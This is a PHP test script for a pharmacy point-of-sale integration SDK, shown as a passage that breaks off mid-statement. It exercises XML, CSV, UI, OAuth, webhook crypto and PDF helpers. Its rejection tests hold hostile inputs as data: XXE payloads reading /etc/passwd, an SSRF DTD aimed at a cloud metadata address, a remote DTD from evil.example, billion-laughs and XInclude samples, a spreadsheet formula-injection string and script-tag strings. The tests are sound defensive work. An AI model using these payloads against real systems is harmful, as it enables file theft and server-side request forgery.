<?php

declare(strict_types=1);

require dirname(__DIR__).'/bootstrap.php';

use UniScript\Integration\Result;
use UniScript\PosSdk\Events\Event;
use UniScript\PosSdk\Events\OrderEvent;
use UniScript\PosSdk\Events\ScheduleEvent;
use UniScript\PosSdk\Events\WebhookEvent;
use UniScript\PosSdk\Host;
use UniScript\PosSdk\Outcomes\ActionResult;
use UniScript\PosSdk\Outcomes\CatalogPageSynced;
use UniScript\PosSdk\Outcomes\ConnectionUnhealthy;
use UniScript\PosSdk\Outcomes\ConnectionVerified;
use UniScript\PosSdk\Outcomes\EntityLinked;
use UniScript\PosSdk\Outcomes\OrderAccepted;
use UniScript\PosSdk\Outcomes\OrderCancellationAccepted;
use UniScript\PosSdk\Outcomes\OrderCancellationDenied;
use UniScript\PosSdk\Outcomes\OrderCancelledByPos;
use UniScript\PosSdk\Outcomes\OrderHoldReported;
use UniScript\PosSdk\Outcomes\OrderNotFound;
use UniScript\PosSdk\Outcomes\OrderOutcomeUnknown;
use UniScript\PosSdk\Outcomes\OrderRejected;
use UniScript\PosSdk\Outcomes\OrderRejectedByPos;
use UniScript\PosSdk\Outcomes\OrderShipmentUpdated;
use UniScript\PosSdk\Outcomes\OrderStatusUpdated;
use UniScript\PosSdk\Outcomes\PricingQuoted;
use UniScript\PosSdk\Outcomes\ReferenceSynced;
use UniScript\PosSdk\Outcomes\UiBlocks;
use UniScript\PosSdk\Outcomes\UiProjections;
use UniScript\PosSdk\Package;
use UniScript\PosSdk\Support\CsvHelper;
use UniScript\PosSdk\Support\DateHelper;
use UniScript\PosSdk\Support\PdfDocumentBuilder;
use UniScript\PosSdk\Support\SafeErrorBuilder;
use UniScript\PosSdk\Support\UiBuilder;
use UniScript\PosSdk\Support\XmlHelper;
use UniScript\PosSdk\Testing\TestHost;

$assertions = 0;
$check = static function (bool $condition, string $label) use (&$assertions): void {
    $assertions++;
    if (! $condition) {
        throw new RuntimeException('sdk_v2_failed:'.$label);
    }
};
$reject = static function (callable $operation, string $label) use ($check): void {
    try {
        $operation();
    } catch (Throwable) {
        $check(true, $label);

        return;
    }
    $check(false, 'expected_rejection:'.$label);
};

// 1. XmlHelper build, parse, SOAP, and strict XXE/DTD/Billion-Laughs/XInclude rejection
$xml = XmlHelper::build('Order', [
    'Id' => 'ORD-123',
    'Note' => 'Dose < 5mg & safe',
    'Items' => ['Item' => [['@attributes' => ['line' => '1'], '@value' => 'Drug A'], ['@attributes' => ['line' => '2'], '@value' => 'Drug B']]],
]);
$parsed = XmlHelper::parse($xml);
$check($parsed['Order']['Id'] === 'ORD-123' && $parsed['Order']['Note'] === 'Dose < 5mg & safe' && count($parsed['Order']['Items']['Item']) === 2, 'xml_build_and_parse_roundtrip');

$soap = XmlHelper::soapEnvelope('SubmitOrder', ['OrderId' => 'ORD-99'], 'https://vendor.example/soap', ['AuthToken' => '{{token:t1}}']);
$soapBody = XmlHelper::parseSoapBody($soap);
$check(($soapBody['SubmitOrder']['OrderId'] ?? null) === 'ORD-99', 'xml_soap_roundtrip');

$xxePayloads = [
    'file_xxe' => '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><Order><Note>&xxe;</Note></Order>',
    'ssrf_dtd' => '<?xml version="1.0"?><!DOCTYPE foo SYSTEM "http://169.254.169.254/latest/meta-data/"><Order/>',
    'billion_laughs' => '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;">]><Order>&lol2;</Order>',
    'param_entity' => '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://evil.example/dtd"> %xxe;]><Order/>',
    'xinclude' => '<?xml version="1.0"?><Order xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></Order>',
    'null_byte' => "<Order>a\0b</Order>",
    'malformed' => '<Order><Unclosed></Order>',
];
foreach ($xxePayloads as $name => $payload) {
    $reject(static fn () => XmlHelper::parse($payload), 'xml_xxe_blocked:'.$name);
    $reject(static fn () => XmlHelper::parseDom($payload), 'xml_dom_xxe_blocked:'.$name);
}

// 2. CsvHelper parse + build with formula neutralization
$csv = CsvHelper::build([
    ['sku' => 'SKU-1', 'name' => 'Saline, 0.9%', 'formula' => '=CMD|"/C calc"!A0'],
    ['sku' => 'SKU-2', 'name' => 'Normal', 'formula' => '+1+1'],
]);
$check(str_contains($csv, "'=CMD") && str_contains($csv, "'+1+1"), 'csv_formula_neutralized');
$parsedCsv = CsvHelper::parse("\xEF\xBB\xBF".$csv);
$check(count($parsedCsv) === 2 && $parsedCsv[0]['name'] === 'Saline, 0.9%', 'csv_bom_and_quotes_parsed');

// 3. DateHelper
$check(preg_match('/\A\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z\z/', DateHelper::nowUtc()) === 1, 'date_now_utc');
$check(DateHelper::toUtc('2026-06-15 10:00:00', 'America/New_York') === '2026-06-15T14:00:00Z', 'date_to_utc_timezone');
$check(DateHelper::formatDate('1985-12-10', 'm/d/Y') === '12/10/1985', 'date_format_dob');
$check(DateHelper::isValidTimezone('America/New_York') && ! DateHelper::isValidTimezone('Mars/Olympus'), 'date_timezone_check');
$check(DateHelper::isExpired('2020-01-01T00:00:00Z') && ! DateHelper::isExpired('2099-01-01T00:00:00Z'), 'date_expired');
$check(DateHelper::isWithinSkew(time(), 60) && ! DateHelper::isWithinSkew(time() - 600, 60), 'date_skew');

// 4. SafeErrorBuilder
$errBuilder = SafeErrorBuilder::make()->field('order.patient.dob', 'field.required', ['label' => "DOB<script>\u{202E}"]);
$check($errBuilder->hasErrors() && $errBuilder->fieldErrors()[0]['message_parameters']['label'] === 'DOBscript', 'safe_error_sanitizes_html_and_bidi');
$check(SafeErrorBuilder::mapVendorError(401) === 'vendor.authentication_failed', 'vendor_401_mapped');
$check(SafeErrorBuilder::mapVendorError(422, 'E_NDC', ['E_NDC' => 'order.invalid_ndc']) === 'order.invalid_ndc', 'vendor_code_mapped');

// 5. UiBuilder covers all 15 Tier 1 primitives (19 types) + strict sender.order.fulfillment allowlist + exact host closed keys
$tree = UiBuilder::make()
    ->add(UiBuilder::banner('info', 'Connected', 'Ready for orders', icon: 'info'))
    ->add(UiBuilder::grid([
        UiBuilder::card('Summary', [
            UiBuilder::keyValueList([['label' => 'Store', 'value' => 'STORE-1', 'copyable' => true, 'badge' => UiBuilder::badge('Live', 'success')]]),
            UiBuilder::checklist([['label' => 'Auth', 'status' => 'pass', 'level' => 'required']]),
            UiBuilder::timeline([['label' => 'Accepted', 'status' => 'completed', 'timestamp' => '2026-12-19T10:00:00Z']]),
        ], subtitle: 'Live', badge: UiBuilder::badge('Active', 'success'), footerActions: [
            UiBuilder::actionGroup([
                UiBuilder::actionButton('pos.sync', 'Sync Now', ['variant' => 'primary', 'mode' => 'async']),
                UiBuilder::documentAction('upload_pdf', 'pos.upload_rx', 'Upload Rx PDF', ['max_bytes' => 8388608, 'accept_mime_types' => ['application/pdf']]),
            ]),
        ]),
        UiBuilder::stack([
            UiBuilder::form('link-form', 'pos.link', [['name' => 'ref', 'widget' => 'text', 'label' => 'Ref']]),
            UiBuilder::entityPicker('patient_ref', 'patient', 'Find POS Patient', ['auto_suggest' => true, 'min_chars' => 2]),
            UiBuilder::navigationLink('webhooks.index', 'Open Webhooks Hub'),
            UiBuilder::navigationLink('package_documentation', 'Setup Guide', anchor: '#webhooks'),
            UiBuilder::text('Plain text note', 'neutral', 'sm', 'medium'),
            UiBuilder::divider('Details'),
            UiBuilder::emptyState('No alerts', 'All orders synced cleanly.'),
        ]),
    ], 2))
    ->add(UiBuilder::tabs([
        [
            'id' => 'subs',
            'label' => 'Subscriptions',
            'badge' => UiBuilder::inlineBadge('1', 'info'),
            'children' => [
                UiBuilder::dataTable(
                    [['key' => 'topic', 'label' => 'Topic']],
                    [['id' => '1', 'cells' => ['topic' => 'order.shipped']]],
                    ['bulk_actions' => [['action_key' => 'pos.disable', 'label' => 'Disable', 'mode' => 'async', 'max_batch_size' => 25]]],
                ),
            ],
        ],
    ], defaultTab: 'subs'))
    ->blocks();
$check(count($tree) === 3, 'ui_builder_all_15_primitives_valid');
// Verify exact host closed keys emitted by UiBuilder
$cardBlock = $tree[1]['children'][0];
$stackBlock = $tree[1]['children'][1];
$tabsBlock = $tree[2];
$tableBlock = $tabsBlock['tabs'][0]['children'][0];
$docActionBlock = $cardBlock['footer_actions'][0]['actions'][1];
$check(! isset($cardBlock['badge']['type']) && ($cardBlock['badge']['label'] ?? null) === 'Active', 'ui_inline_badge_strips_type');
$check(! isset($cardBlock['children'][0]['items'][0]['badge']['type']), 'ui_kv_inline_badge_strips_type');
$check(($docActionBlock['operation'] ?? null) === 'upload_pdf' && ($docActionBlock['action_key'] ?? null) === 'pos.upload_rx' && ! isset($docActionBlock['kind']), 'ui_document_action_host_keys');
$check(($tableBlock['bulk_actions'][0]['max_batch_size'] ?? null) === 25 && ! isset($tableBlock['bulk_actions'][0]['max_items']), 'ui_table_bulk_max_batch_size');
$check(($tabsBlock['tabs'][0]['id'] ?? null) === 'subs' && ($tabsBlock['default_tab'] ?? null) === 'subs' && ! isset($tabsBlock['tabs'][0]['key']), 'ui_tabs_id_and_default_tab');
$check(($stackBlock['children'][3]['anchor'] ?? null) === '#webhooks' && ! isset($stackBlock['children'][3]['params']), 'ui_nav_top_level_anchor');
$check(($stackBlock['children'][4]['tone'] ?? null) === 'neutral' && ($stackBlock['children'][4]['size'] ?? null) === 'sm' && ($stackBlock['children'][4]['weight'] ?? null) === 'medium' && ! isset($stackBlock['children'][4]['variant']), 'ui_text_tone_size_weight');
$check(($stackBlock['children'][6]['body'] ?? null) === 'All orders synced cleanly.' && ! isset($stackBlock['children'][6]['description']), 'ui_empty_state_body');

$senderPayload = UiBuilder::senderFulfillment('shipped', true, true, false, 'UPS', '2026-12-19');
$check($senderPayload === ['milestone_code' => 'shipped', 'tracking_present' => true, 'shipped' => true, 'delivered' => false, 'carrier' => 'UPS', 'date' => '2026-12-19'], 'ui_sender_fulfillment_strict_allowlist');

$reject(static fn () => UiBuilder::badge('<script>alert(1)</script>'), 'ui_rejects_html_tags');
$reject(static fn () => UiBuilder::text("Spoof\u{202E}Text"), 'ui_rejects_bidi_chars');
$reject(static fn () => UiBuilder::dataTable([['key' => 'a', 'label' => 'A']], [], ['bulk_actions' => [['action_key' => 'pos.x', 'label' => 'X', 'mode' => 'sync']]]), 'ui_bulk_action_sync_rejected');
$reject(static fn () => UiBuilder::dataTable([['key' => 'a', 'label' => 'A']], [], ['bulk_actions' => [['action_key' => 'pos.x', 'label' => 'X', 'mode' => 'async', 'max_batch_size' => 51]]]), 'ui_bulk_action_over_50_rejected');
$reject(static fn () => UiBuilder::navigationLink('https://evil.example', 'Evil'), 'ui_external_navigation_rejected');
$reject(static fn () => UiBuilder::navigationLink('orders.show', 'Order', anchor: '#bad-non-doc'), 'ui_anchor_on_non_doc_rejected');
$reject(static fn () => UiBuilder::documentAction('upload_pdf', 'pos.upload', 'Too Big', ['max_bytes' => 8388609]), 'ui_document_over_8mib_rejected');
$reject(static fn () => UiBuilder::entityPicker('patient_ref', 'patient', 'Find', ['selected_label' => 'Forbidden']), 'ui_entity_picker_unsupported_option_rejected');
$reject(static fn () => UiBuilder::senderFulfillment('Shipped With Spaces', true, true, false), 'ui_sender_fulfillment_prose_rejected');
$deep = UiBuilder::stack([UiBuilder::stack([UiBuilder::stack([UiBuilder::stack([UiBuilder::stack([UiBuilder::stack([UiBuilder::text('depth 7')])])])])])]);
$reject(static fn () => UiBuilder::validateTree([$deep]), 'ui_depth_over_6_rejected');

// 6. TestHost: static fluent builders, OAuth token acquisition/caching/invalidation, capture_secret, response scrubbing,
//    per-step idempotency, JWE & AES-GCM & dual-key HMAC, resources.read, storage CRUD, and all Outcome types!
$pkg = Package::define()
    ->onSchedule(static function (ScheduleEvent $event, Host $host): Result {
        // Test OAuth acquire_token + capture_secret rotation + storage optimistic revision
        $tok = $host->http()->acquireToken([
            'url' => 'https://auth.vendor.example/oauth/token',
            'headers' => ['X-Vendor-ID' => '{{vault.vendor_id}}'],
            'body' => ['grant_type' => 'client_credentials', 'secret' => '{{vault.client_secret}}'],
            'token_path' => 'access_token',
        ]);
        $resp = $host->http()->post('https://api.vendor.example/v2/rotate-secret', [
            'headers' => ['Authorization' => "Bearer {$tok}"],
            'idempotency_step' => 'rotate_secret',
            'capture_secret' => ['field' => 'client_secret', 'json_path' => 'data.new_secret'],
            'json' => ['confirm' => true],
        ]);
        $host->http()->invalidateToken($tok);
        $prev = $host->storage()->get('last_rotation');
        $saved = $host->storage()->put('last_rotation', ['rotated' => $resp->secretRotated()], $prev['revision'] ?? 0);
        $host->storage()->delete('temp_flag');

        return Result::v2('success', 'secret.rotated', [
            'rotated' => $resp->secretRotated(),
            'body_contains_new_secret' => str_contains($resp->body(), 'BRAND-NEW-ROTATED-SECRET'),
            'body_contains_old_secret' => str_contains($resp->body(), 'INITIAL-SUPER-SECRET'),
            'storage_revision' => $saved['revision'],
        ]);
    }, 'rotate_credentials')

    ->onWebhook(static function (WebhookEvent $event, Host $host): Result {
        // Test JWE decryption + dual-key HMAC verification
        $sigOk = $host->crypto()->verifyHmac('webhook_secret', $event->rawBody(), (string) $event->header('X-Sig'), 'sha256', 'hex');
        if (! $sigOk) {
            return Result::v2('validation_rejection', 'webhook.bad_sig');
        }
        $plain = $host->crypto()->jweDecrypt('jwe_key', $event->rawBody());
        $data = json_decode($plain, true, 16, JSON_THROW_ON_ERROR);
        $host->emit(new OrderStatusUpdated($data['order_id'], 'completed', 'Delivered', receiptHandle: $event->receiptHandle()));

        return Result::v2('success', 'webhook.jwe_decoded');
    })

    ->onPricingQuote(static function (Event $event, Host $host): PricingQuoted {
        $order = $host->resources()->order('ord-1');
        $refs = $host->resources()->references();
        $open = $host->resources()->openOrders();

        return new PricingQuoted('usd', 4500, [['sku' => $order['sku'] ?? 'N/A', 'refs' => count($refs), 'open' => count($open['records'])]]);
    })

    ->onOrderReship(static function (OrderEvent $event, Host $host): OrderAccepted {
        $resp = $host->http()->post('https://api.vendor.example/v2/reship', [
            'headers' => ['Authorization' => 'Basic {{vault_basic:api_user:api_pass}}'],
            'idempotency_step' => 'reship_order',
            'json' => ['source_order' => $event->reshipment()['source_order_uuid'] ?? ''],
        ]);

        return new OrderAccepted((string) $resp->json('order_id'), (string) $resp->attemptId());
    });

// Test static entry point TestHost::fakeHttp([...])->withConfig([...])->withVaultSecrets([...])->forPackage(...)
$host = TestHost::fakeHttp([
    'POST https://auth.vendor.example/oauth/token' => TestHost::jsonResponse(['access_token' => 'opaque-vendor-jwt', 'expires_in' => 600]),
    'POST https://api.vendor.example/v2/rotate-secret' => TestHost::jsonResponse([
        'ok' => true,
        'echo_leaked' => 'INITIAL-SUPER-SECRET',
        'data' => ['new_secret' => 'BRAND-NEW-ROTATED-SECRET'],
    ]),
    'POST https://api.vendor.example/v2/reship' => TestHost::jsonResponse(['order_id' => 'RESHIP-42'], 201),
])
    ->withConfig(['mode' => 'sandbox'])
    ->withVaultSecrets([
        'vendor_id' => 'VEND-01',
        'client_secret' => 'INITIAL-SUPER-SECRET',
        'api_user' => 'pharm_user',
        'api_pass' => 'pharm_pass_999',
        'webhook_secret' => 'current-hmac-key-1234',
        'previous_webhook_secret' => 'previous-hmac-key-9999',
        'jwe_key' => 'fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210',
    ])
    ->withResources([
        'orders' => ['ord-1' => ['sku' => 'MED-1']],
        'references' => [['id' => 'ref-1']],
        'open_orders' => [['order_id' => 'ord-1']],
    ])
    ->forPackage($pkg);

$rotRes = $host->dispatch('schedule.tick', [], ['schedule_key' => 'rotate_credentials']);
$rotRes->assertSucceeded();
$check($rotRes->data()['rotated'] === true, 'capture_secret_rotated');
$check($rotRes->data()['body_contains_new_secret'] === false, 'captured_secret_stripped_from_response');
$check($rotRes->data()['body_contains_old_secret'] === false, 'vault_secret_scrubbed_from_response');
$check($rotRes->data()['storage_revision'] === 1 && $host->storageGet('last_rotation')['rotated'] === true, 'storage_kv_put_get_works');
$host->assertVaultSecret('client_secret', 'BRAND-NEW-ROTATED-SECRET');
$host->assertHttpSent('POST', 'https://api.vendor.example/v2/rotate-secret', static fn (array $call): bool => ($call['hydrated_headers']['Authorization'] ?? '') === 'Bearer opaque-vendor-jwt');
$assertions += 2;

// Test JWE encrypted webhook signed with PREVIOUS HMAC key (dual-key rotation grace window!)
$jweRes = $host->simulateWebhook('POST', [], [], ['order_id' => 'ORD-JWE-1'], [
    'encrypt' => ['algorithm' => 'jwe', 'key_field' => 'jwe_key'],
    'sign_hmac' => ['key_field' => 'previous_webhook_secret', 'header' => 'X-Sig', 'algorithm' => 'sha256', 'encoding' => 'hex'],
]);
$jweRes->assertSucceeded()->assertOutcomeEmitted('order.status_updated', static fn (array $p): bool => $p['external_order_reference'] === 'ORD-JWE-1' && $p['normalized_status'] === 'completed');
$assertions++;

// Test resources.read via pricing.quote
$quoteRes = $host->dispatch('pricing.quote');
$quoteRes->assertSucceeded()->assertOutcomeEmitted('pricing.quoted', static fn (array $p): bool => $p['currency'] === 'USD' && $p['total_cents'] === 4500 && $p['line_items'][0]['sku'] === 'MED-1');
$assertions++;

// Test vault_basic hydration + per-step idempotency replay!
$host->resetRecordedCalls();
$reshipEnv = ['idempotency_key' => 'reship-idem-fixed'];
$r1 = $host->dispatch('order.reship', ['reshipment' => ['source_order_uuid' => 'src-1']], $reshipEnv);
$r2 = $host->dispatch('order.reship', ['reshipment' => ['source_order_uuid' => 'src-1']], $reshipEnv);
$r1->assertKind('remote_acceptance');
$r2->assertKind('remote_acceptance');
$host->assertHttpCount(1); // Replayed idempotently on second call!
$host->assertHttpSent('POST', 'https://api.vendor.example/v2/reship', static fn (array $call): bool => ($call['hydrated_headers']['Authorization'] ?? '') === 'Basic '.base64_encode('pharm_user:pharm_pass_999'));
$assertions += 3;

// Verify all 20 named Outcome classes construct cleanly and produce valid toArray() shapes
$allOutcomes = [
    new ConnectionVerified('ok'),
    new ConnectionUnhealthy('vendor.down'),
    new OrderAccepted('ORD-1', 'att-1'),
    new OrderRejected('order.invalid'),
    new OrderOutcomeUnknown('order.unknown', 'att-1'),
    new OrderNotFound('order.not_found', 'att-1'),
    new OrderStatusUpdated('ORD-1', 'in_progress'),
    new OrderShipmentUpdated('ORD-1', '1Z999', 'UPS'),
    new OrderCancellationAccepted('ORD-1', 'att-2'),
    new OrderCancellationDenied('order.already_shipped', 'ORD-1'),
    new OrderRejectedByPos('ORD-1'),
    new OrderCancelledByPos('ORD-1'),
    new OrderHoldReported('ORD-1', 'hold.clinical'),
    EntityLinked::patient('pat-1', 'POS-PAT-1'),
    new CatalogPageSynced([['external_id' => 'P1', 'name' => 'Drug']]),
    new ReferenceSynced('statuses', [['code' => 'A', 'label' => 'Active']]),
    new PricingQuoted('USD', 1000),
    new UiBlocks([UiBuilder::badge('OK', 'success')]),
    UiProjections::single('orders.list.badge', 'order', 'ord-1', [UiBuilder::badge('OK', 'success')]),
    ActionResult::ok('action.done'),
];
foreach ($allOutcomes as $outcome) {
    $arr = $outcome->toArray();
    $check(is_string($arr['type']) && $arr['type'] !== '' && is_array($arr['payload']), 'outcome_shape:'.$outcome->type());
}

// Verify Package::toRuntimeMap() returns callable map for Runtime
$runtimeMap = $pkg->toRuntimeMap();
$check(isset($runtimeMap['package.describe'], $runtimeMap['connection.validate'], $runtimeMap['order.reship'], $runtimeMap['schedule.tick']), 'to_runtime_map_complete');

// 7. PdfDocumentBuilder fluent spec + strict host-parity validation
$pdfSpec = PdfDocumentBuilder::make('Custom Fulfillment Packet')
    ->subtitle('Location #104')
    ->banner('PRIORITY DISPATCH')
    ->metadata(['Order ID' => 'ORD-500', 'Refrigerated' => true, 'Boxes' => 2])
    ->section('Patient Details')
    ->keyValues([
        ['label' => 'Patient', 'value' => 'Grace Hopper'],
        ['key' => 'DOB', 'value' => '1906-12-09'],
    ])
    ->paragraph('Ship via insulated overnight container.')
    ->section('Line Items', static function (PdfDocumentBuilder $b): void {
        $b->table(
            ['SKU', 'Medication', 'Qty'],
            [
                ['SKU-1', 'Insulin Glargine', 3],
                ['SKU-2', 'Alcohol Swabs'],
            ],
        );
    })
    ->notes('Call pharmacy upon receipt.')
    ->notes(['Keep between 2C and 8C.'])
    ->footer('Confidential pharmacy document')
    ->paper('a4')
    ->orientation('landscape')
    ->toArray();

$check($pdfSpec['title'] === 'Custom Fulfillment Packet', 'pdf_builder_title');
$check($pdfSpec['subtitle'] === 'Location #104' && $pdfSpec['banner'] === 'PRIORITY DISPATCH', 'pdf_builder_subtitle_banner');
$check($pdfSpec['metadata'][1] === ['label' => 'Refrigerated', 'value' => 'Yes'] && $pdfSpec['metadata'][2] === ['label' => 'Boxes', 'value' => '2'], 'pdf_builder_metadata_scalar_normalization');
$check(count($pdfSpec['sections']) === 2 && $pdfSpec['sections'][0]['heading'] === 'Patient Details' && $pdfSpec['sections'][0]['paragraphs'] === ['Ship via insulated overnight container.'], 'pdf_builder_sections_fluent');
$check($pdfSpec['sections'][1]['table']['columns'] === ['SKU', 'Medication', 'Qty'] && $pdfSpec['sections'][1]['table']['rows'][1] === ['SKU-2', 'Alcohol Swabs', ''], 'pdf_builder_table_pads_short_rows');
$check($pdfSpec['notes'] === ['Call pharmacy upon receipt.', 'Keep between 2C and 8C.'] && $pdfSpec['footer'] === 'Confidential pharmacy document', 'pdf_builder_notes_footer');
$check($pdfSpec['paper'] === 'a4' && $pdfSpec['orientation'] === 'landscape', 'pdf_builder_layout');

$reject(static fn () => PdfDocumentBuilder::make()->toArray(), 'pdf_builder_requires_title');
$reject(static fn () => PdfDocumentBuilder::make('Title')->paper('legal'), 'pdf_builder_rejects_invalid_paper');
$reject(static fn () => PdfDocumentBuilder::make('Title')->orientation('diagonal'), 'pdf_builder_rejects_invalid_orientation');
$reject(static fn () => PdfDocumentBuilder::make('Title')->table([], []), 'pdf_builder_rejects_empty_columns');
$reject(static fn () => PdfDocumentBuilder::make('Title')->table(['A'], [['1', '2']]), 'pdf_builder_rejects_wide_row');
$reject(static fn () => PdfDocumentBuilder::validateSpec(['title' => 'Ok', 'unknown_key' => 1]), 'pdf_builder_rejects_unknown_spec_key');

// 8. DocumentsClient + TestHost: resolvePrescriptionPdf, renderStructuredPdf, renderHtmlPdf, idempotency,
//    manifest permissions, controlled-substance & sender-PDF guards, {{doc_base64:*}} and multipart doc_handle!
$docPkg = Package::define()
    ->onOrderSubmit(static function (OrderEvent $event, Host $host): Result {
        $action = (string) ($event->get('test_action') ?? 'resolve_and_render');

        if ($action === 'resolve_only') {
            $resolved = $host->documents()->resolvePrescriptionPdf((bool) ($event->get('generate_if_missing') ?? false));

            return Result::v2('success', 'doc.resolved', ['document' => $resolved]);
        }

        if ($action === 'render_html') {
            $rendered = $host->documents()->renderHtmlPdf(
                documentRole: (string) ($event->get('role') ?? 'order_cover_sheet'),
                html: (string) ($event->get('html') ?? '<h1>Cover</h1><p>Order summary</p>'),
                documentKey: is_string($event->get('key')) ? (string) $event->get('key') : null,
                options: is_array($event->get('options')) ? $event->get('options') : [],
            );

            return Result::v2('success', 'doc.rendered_html', ['document' => $rendered]);
        }

        if ($action === 'render_structured') {
            $role = (string) ($event->get('role') ?? 'order_cover_sheet');
            $key = is_string($event->get('key')) ? (string) $event->get('key') : null;
            $builder = PdfDocumentBuilder::make('Order Packet '.$event->orderId())
                ->section('Summary')
                ->keyValues(['Order' => $event->orderId()]);
            $first = $host->documents()->renderStructuredPdf($role, $builder, $key);
            $second = ($event->get('render_twice') ?? false) === true
                ? $host->documents()->renderStructuredPdf($role, $builder, $key)
                : null;

            return Result::v2('success', 'doc.rendered_structured', ['first' => $first, 'second' => $second]);
        }

        if ($action === 'render_key_conflict') {
            $builder = PdfDocumentBuilder::make('First Role Doc');
            $host->documents()->renderStructuredPdf('order_cover_sheet', $builder, 'shared-key');
            $host->documents()->renderStructuredPdf('packing_slip', $builder, 'shared-key');

            return Result::v2('success', 'doc.conflict_unreachable');
        }

        if ($action === 'render_over_limit') {
            $builder = PdfDocumentBuilder::make('Doc');
            $host->documents()->renderStructuredPdf('order_cover_sheet', $builder, 'doc-1');
            $host->documents()->renderStructuredPdf('packing_slip', $builder, 'doc-2');
            $host->documents()->renderStructuredPdf('fulfillment_packet', $builder, 'doc-3');

            return Result::v2('success', 'doc.limit_unreachable');
        }

        if ($action === 'render_direct') {
            $flat = $host->documents()->renderPdf([
                'mode' => 'structured',
                'document_role' => 'fulfillment_packet',
                'document_key' => 'direct-flat',
                'title' => 'Direct Flat Structured PDF',
                'paper' => 'letter',
                'orientation' => 'portrait',
            ]);
            $nested = $host->documents()->renderPdf([
                'mode' => 'structured',
                'document_role' => 'packing_slip',
                'document_key' => 'direct-nested',
                'spec' => PdfDocumentBuilder::make('Direct Nested Builder PDF'),
            ]);

            return Result::v2('success', 'doc.rendered_direct', ['flat' => $flat, 'nested' => $nested]);
        }

        // Default: resolve (generating if missing), render cover sheet, send BOTH {{doc_base64:*}} and multipart doc_handle!
        $rx = $host->documents()->resolvePrescriptionPdf(generateIfMissing: true);
        $cover = $host->documents()->renderStructuredPdf(
            'order_cover_sheet',
            PdfDocumentBuilder::make('Vendor Cover Sheet')->paragraph('Attach with prescription.'),
            'cover-sheet',
        );
        $jsonResp = $host->http()->post('https://api.vendor.example/v2/orders', [
            'idempotency_step' => 'send_json_docs',
            'json' => [
                'order_id' => $event->orderId(),
                'rx_base64' => '{{doc_base64:'.$rx['doc_handle'].'}}',
            ],
        ]);
        $mpResp = $host->http()->post('https://api.vendor.example/v2/orders/upload', [
            'idempotency_step' => 'send_multipart_doc',
            'multipart' => [
                ['name' => 'order_id', 'contents' => $event->orderId()],
                ['name' => 'cover_pdf', 'doc_handle' => $cover['doc_handle'], 'filename' => 'cover.pdf'],
            ],
        ]);

        return Result::v2('remote_acceptance', 'order.accepted', [
            'rx' => $rx,
            'cover' => $cover,
            'json_status' => $jsonResp->status(),
            'multipart_status' => $mpResp->status(),
        ]);
    });

$docsManifest = [
    'package_id' => 'uniscript/doc-test',
    'documents' => [
        'prescription_pdf' => 'optional',
        'allow_package_pdf_generation' => true,
        'allowed_document_roles' => ['prescription_pdf', 'order_cover_sheet', 'packing_slip', 'fulfillment_packet'],
        'max_documents_per_order' => 2,
    ],
];

// 8a. Missing prescription PDF -> resolvePrescriptionPdf(false) returns null
$missingRxHost = TestHost::forPackage($docPkg, $docsManifest);
$missingRes = $missingRxHost->dispatch('order.submit', ['order' => ['order_id' => 'ord-doc-1'], 'test_action' => 'resolve_only', 'generate_if_missing' => false]);
$check($missingRes->data()['document'] === null, 'resolve_rx_pdf_missing_returns_null');

// 8b. Sender-supplied prescription PDF -> resolvePrescriptionPdf(false) returns handle with source=sender_supplied, system_generated=false
$senderPdfBytes = "%PDF-1.4\n% sender signed rx\n%%EOF\n";
$senderRxHost = TestHost::forPackage($docPkg, $docsManifest)->withPrescriptionPdf($senderPdfBytes, 'sender_supplied');
$senderRes = $senderRxHost->dispatch('order.submit', ['order' => ['order_id' => 'ord-doc-2'], 'test_action' => 'resolve_only', 'generate_if_missing' => false]);
$senderDoc = $senderRes->data()['document'];
$check(
    is_array($senderDoc)
    && str_starts_with($senderDoc['doc_handle'], 'order-attachment:')
    && $senderDoc['sha256'] === hash('sha256', $senderPdfBytes)
    && $senderDoc['bytes'] === strlen($senderPdfBytes)
    && $senderDoc['source'] === 'sender_supplied'
    && $senderDoc['system_generated'] === false,
    'resolve_sender_supplied_rx_pdf',
);

// 8c. Sender-supplied prescription PDF blocks package rendering `prescription_pdf`, but ALLOWS `order_cover_sheet`
$reject(static fn () => $senderRxHost->dispatch('order.submit', [
    'order' => ['order_id' => 'ord-doc-2'],
    'test_action' => 'render_structured',
    'role' => 'prescription_pdf',
]), 'render_prescription_pdf_refused_when_sender_supplied_exists');
$coverAlongsideSender = $senderRxHost->dispatch('order.submit', [
    'order' => ['order_id' => 'ord-doc-2'],
    'test_action' => 'render_structured',
    'role' => 'order_cover_sheet',
    'key' => 'cover-1',
    'render_twice' => true,
]);
$check(
    $coverAlongsideSender->data()['first']['reused'] === false
    && $coverAlongsideSender->data()['second']['reused'] === true
    && $coverAlongsideSender->data()['first']['doc_handle'] === $coverAlongsideSender->data()['second']['doc_handle']
    && $coverAlongsideSender->data()['first']['sha256'] === $coverAlongsideSender->data()['second']['sha256'],
    'render_structured_pdf_idempotent_reuse_per_document_key',
);

// 8d. Controlled substance refuses BOTH resolvePrescriptionPdf(true) AND renderStructuredPdf('prescription_pdf'), but allows `order_cover_sheet`
$csHost = TestHost::forPackage($docPkg, $docsManifest)->withControlledSubstance();
$reject(static fn () => $csHost->dispatch('order.submit', [
    'order' => ['order_id' => 'ord-cs-1'],
    'test_action' => 'resolve_only',
    'generate_if_missing' => true,
]), 'controlled_substance_refuses_system_generated_rx_pdf');
$reject(static fn () => $csHost->dispatch('order.submit', [
    'order' => ['order_id' => 'ord-cs-1'],
    'test_action' => 'render_structured',
    'role' => 'prescription_pdf',
]), 'controlled_substance_refuses_package_generated_rx_pdf');
$csCover = $csHost->dispatch('order.submit', [
    'order' => ['order_id' => 'ord-cs-1'],
    'test_action' => 'render_structured',
    'role' => 'order_cover_sheet',
]);
$check(str_starts_with($csCover->data()['first']['doc_handle'], 'order-attachment:'), 'controlled_substance_still_allows_cover_sheet');

// 8e. Non-prescription order injects mandatory non-prescription banner into package-generated `prescription_pdf`
$nonRxHost = TestHost::forPackage($docPkg, $docsManifest)->withNonPrescriptionOrder();
$nonRxRes = $nonRxHost->dispatch('order.submit', [
